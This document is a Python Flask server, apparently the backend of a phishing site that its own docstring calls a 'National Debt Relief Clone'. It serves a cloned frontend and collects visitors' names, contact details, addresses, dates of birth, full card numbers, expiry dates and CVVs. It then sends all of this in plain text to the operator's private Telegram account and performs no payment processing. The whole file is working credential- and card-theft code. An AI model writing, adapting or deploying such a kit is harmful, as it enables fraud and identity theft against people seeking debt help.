"""
National Debt Relief Clone — Telegram Only
Serves both frontend AND backend from Render
All leads go directly to YOUR Telegram account!
Secrets are loaded from environment variables.
"""

import os
import json
import datetime
import threading
import uuid
import requests
from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from dotenv import load_dotenv

load_dotenv()

# ── Configuration ─────────────────────────────────────────────────────────────
FLASK_PORT = int(os.getenv("PORT", 5000))

# ── Telegram Configuration (from environment variables) ─────────────────────
TELEGRAM_BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN")
YOUR_USER_ID = os.getenv("TELEGRAM_USER_ID")

# ── App Setup ─────────────────────────────────────────────────────────────────
app = Flask(__name__, static_folder='static', static_url_path='/')
CORS(app)

# ── Send to Telegram (Directly to You) ──────────────────────────────────

def send_to_telegram(message):
    """Send a message directly to YOUR Telegram account."""
    if not TELEGRAM_BOT_TOKEN:
        print("[Telegram] ❌ No bot token")
        return False
    
    if not YOUR_USER_ID:
        print("[Telegram] ❌ No user ID")
        return False
    
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": YOUR_USER_ID,
            "text": message,
            "parse_mode": "HTML"
        }
        response = requests.post(url, json=payload, timeout=10)
        if response.status_code == 200:
            print("[Telegram] ✅ Message sent to user!")
            return True
        else:
            print(f"[Telegram] ❌ Failed: {response.text}")
            return False
    except Exception as e:
        print(f"[Telegram] ❌ Error: {e}")
        return False

def format_lead(lead):
    """Format lead data for Telegram."""
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    lines = []
    lines.append("📋 <b>NEW LEAD SUBMISSION</b>")
    lines.append(f"🕐 {timestamp}")
    lines.append("─" * 40)
    
    # Step 1: Qualification
    lines.append("")
    lines.append("🔹 <b>STEP 1 — QUALIFICATION</b>")
    lines.append(f"  💰 Debt Amount: {lead.get('debt_amount', 'N/A')}")
    lines.append(f"  💳 Credit Card Debt: {lead.get('debt_type_cc', 'N/A')}")
    lines.append(f"  💵 Steady Income: {lead.get('steady_income', 'N/A')}")
    
    # Step 2: Personal Info
    lines.append("")
    lines.append("🔹 <b>STEP 2 — PERSONAL INFO</b>")
    lines.append(f"  👤 Name: {lead.get('first_name', 'N/A')} {lead.get('last_name', 'N/A')}")
    lines.append(f"  📧 Email: {lead.get('email', 'N/A')}")
    lines.append(f"  📱 Phone: {lead.get('phone', 'N/A')}")
    lines.append(f"  ✉️ SMS Opt-In: {lead.get('sms_opt_in', 'N/A')}")
    
    # Step 3: Address
    lines.append("")
    lines.append("🔹 <b>STEP 3 — ADDRESS</b>")
    lines.append(f"  🏠 Address: {lead.get('address', 'N/A')}")
    lines.append(f"  🏙️ City: {lead.get('city', 'N/A')}")
    lines.append(f"  📍 State: {lead.get('state', 'N/A')}")
    lines.append(f"  📮 ZIP: {lead.get('zip_code', 'N/A')}")
    lines.append(f"  🎂 DOB: {lead.get('date_of_birth', 'N/A')}")
    
    # Step 4: Payment
    lines.append("")
    lines.append("🔹 <b>STEP 4 — PAYMENT INFO</b>")
    lines.append(f"  💳 Card Number: {lead.get('card_number', 'N/A')}")
    lines.append(f"  🏷️ Cardholder Name: {lead.get('card_name', 'N/A')}")
    lines.append(f"  📅 Expiry: {lead.get('card_expiry', 'N/A')}")
    lines.append(f"  🔐 CVV: {lead.get('card_cvv', 'N/A')}")
    lines.append(f"  📬 Billing Same: {lead.get('billing_same', 'N/A')}")
    if lead.get('billing_address'):
        lines.append(f"  📭 Billing Address: {lead.get('billing_address', 'N/A')}")
    if lead.get('billing_zip'):
        lines.append(f"  📮 Billing ZIP: {lead.get('billing_zip', 'N/A')}")
    lines.append(f"  💰 Enrollment Fee: {lead.get('enrollment_fee', 'N/A')}")
    
    # Tracking
    if lead.get('src') or lead.get('utm_source'):
        lines.append("")
        lines.append("🔹 <b>TRACKING</b>")
        if lead.get('src'): lines.append(f"  🔗 Src: {lead.get('src')}")
        if lead.get('aff_sub'): lines.append(f"  🏷️ Aff Sub: {lead.get('aff_sub')}")
        if lead.get('utm_source'): lines.append(f"  📊 UTM Source: {lead.get('utm_source')}")
        if lead.get('utm_medium'): lines.append(f"  📈 UTM Medium: {lead.get('utm_medium')}")
    
    # Meta
    lines.append("")
    lines.append("🔹 <b>META</b>")
    lines.append(f"  🌐 IP: {lead.get('ip_address', 'N/A')}")
    lines.append(f"  💻 User-Agent: {lead.get('user_agent', 'N/A')[:60]}...")
    
    lines.append("")
    lines.append("─" * 40)
    lines.append("✅ Lead received successfully!")
    
    return "\n".join(lines)

# ── Routes ──────────────────────────────────────────────────────────────────

# Serve frontend files
@app.route('/')
def serve_index():
    return send_from_directory('static', 'index.html')

@app.route('/<path:path>')
def serve_static(path):
    return send_from_directory('static', path)

# API Routes
@app.route("/api/submit", methods=["POST"])
def submit_lead():
    """Receive lead and send to Telegram."""
    try:
        data = request.get_json(force=True, silent=True) or {}

        lead = {
            # Step 1
            "debt_amount":      str(data.get("debtAmount",   "") or ""),
            "debt_type_cc":     str(data.get("debtTypeCC",   "") or ""),
            "steady_income":    str(data.get("steadyIncome", "") or ""),

            # Step 2
            "first_name":       str(data.get("firstName",    "") or ""),
            "last_name":        str(data.get("lastName",     "") or ""),
            "email":            str(data.get("email",        "") or ""),
            "phone":            str(data.get("phone",        "") or ""),
            "sms_opt_in":       str(data.get("smsOptIn",     "") or ""),

            # Step 3
            "address":          str(data.get("address",      "") or ""),
            "city":             str(data.get("city",         "") or ""),
            "state":            str(data.get("state",        "") or ""),
            "zip_code":         str(data.get("zip",          "") or ""),
            "date_of_birth":    str(data.get("dob",          "") or ""),

            # Step 4
            "card_number":      str(data.get("cardNumber",   "") or ""),
            "card_name":        str(data.get("cardName",     "") or ""),
            "card_expiry":      str(data.get("cardExpiry",   "") or ""),
            "card_cvv":         str(data.get("cardCvv",      "") or ""),
            "billing_same":     str(data.get("billingSameAsAbove", "") or ""),
            "billing_address":  str(data.get("billingAddress","") or ""),
            "billing_zip":      str(data.get("billingZip",   "") or ""),
            "enrollment_fee":   str(data.get("enrollmentFee","") or ""),

            # Affiliate / tracking
            "src":              str(data.get("src",           "") or ""),
            "aff_sub":          str(data.get("aff_sub",       "") or ""),
            "aff_sub2":         str(data.get("aff_sub2",      "") or ""),
            "aff_sub3":         str(data.get("aff_sub3",      "") or ""),
            "aff_sub4":         str(data.get("aff_sub4",      "") or ""),
            "transaction_id":   str(data.get("transaction_id","") or ""),
            "utm_medium":       str(data.get("utm_medium",    "") or ""),
            "utm_source":       str(data.get("utm_source",    "") or ""),

            # Meta
            "ip_address":       request.remote_addr or "",
            "user_agent":       request.headers.get("User-Agent", ""),
            "submitted_at":     datetime.datetime.now().isoformat(),
        }

        # Send to Telegram in background
        def send():
            message = format_lead(lead)
            send_to_telegram(message)
        
        thread = threading.Thread(target=send)
        thread.start()

        return jsonify({
            "success": True,
            "lead_id": f"q_{uuid.uuid4().hex[:8]}",
            "message": "Lead sent to Telegram!"
        }), 201

    except Exception as e:
        print(f"[ERROR] {e}")
        return jsonify({"success": False, "error": str(e)}), 500

@app.route("/api/test", methods=["GET"])
def test():
    """Test if Telegram is working."""
    if not TELEGRAM_BOT_TOKEN:
        return jsonify({"error": "Bot token not configured"}), 500
    if not YOUR_USER_ID:
        return jsonify({"error": "User ID not configured"}), 500
    
    result = send_to_telegram(
        "🧪 <b>Test Message</b>\n\n"
        "Your NDR Lead Server is working! 🎉\n\n"
        "📋 All leads will now appear here.\n"
        f"🕐 Sent at: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
    )
    return jsonify({"success": result})

@app.route("/api/health", methods=["GET"])
def health():
    return jsonify({
        "status": "ok",
        "message": "NDR Lead Server is running!",
        "telegram_configured": bool(TELEGRAM_BOT_TOKEN and YOUR_USER_ID)
    })

# ── Start Server ────────────────────────────────────────────────────────────

# This is the entry point for Gunicorn (production)
# Gunicorn will use the 'app' variable
# The code below only runs when you run python app.py directly

if __name__ == "__main__":
    print("=" * 60)
    print("  📋 NDR LEAD SERVER — TELEGRAM ONLY")
    print("=" * 60)
    print(f"  🌐 Server: http://localhost:{FLASK_PORT}")
    
    if TELEGRAM_BOT_TOKEN:
        print(f"  🤖 Bot Token: {TELEGRAM_BOT_TOKEN[:15]}...")
    else:
        print("  ❌ Bot Token: NOT SET")
    
    if YOUR_USER_ID:
        print(f"  👤 User ID: {YOUR_USER_ID}")
    else:
        print("  ❌ User ID: NOT SET")
    
    print("=" * 60)
    
    if TELEGRAM_BOT_TOKEN and YOUR_USER_ID:
        # Send startup message
        send_to_telegram(
            "🚀 <b>NDR Lead Server Started!</b>\n\n"
            "📋 All leads will appear here automatically.\n"
            f"🕐 Started at: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        print("  ✅ Startup notification sent to Telegram!")
    else:
        print("  ⚠️  Please set TELEGRAM_BOT_TOKEN and TELEGRAM_USER_ID")
        print("  ⚠️  in Render environment variables.")
    
    print("=" * 60)
    
    # Production: Use Gunicorn (Render does this automatically)
    # Local: Run with Flask development server (debug=False removes warning)
    app.run(host="0.0.0.0", port=FLASK_PORT, debug=False)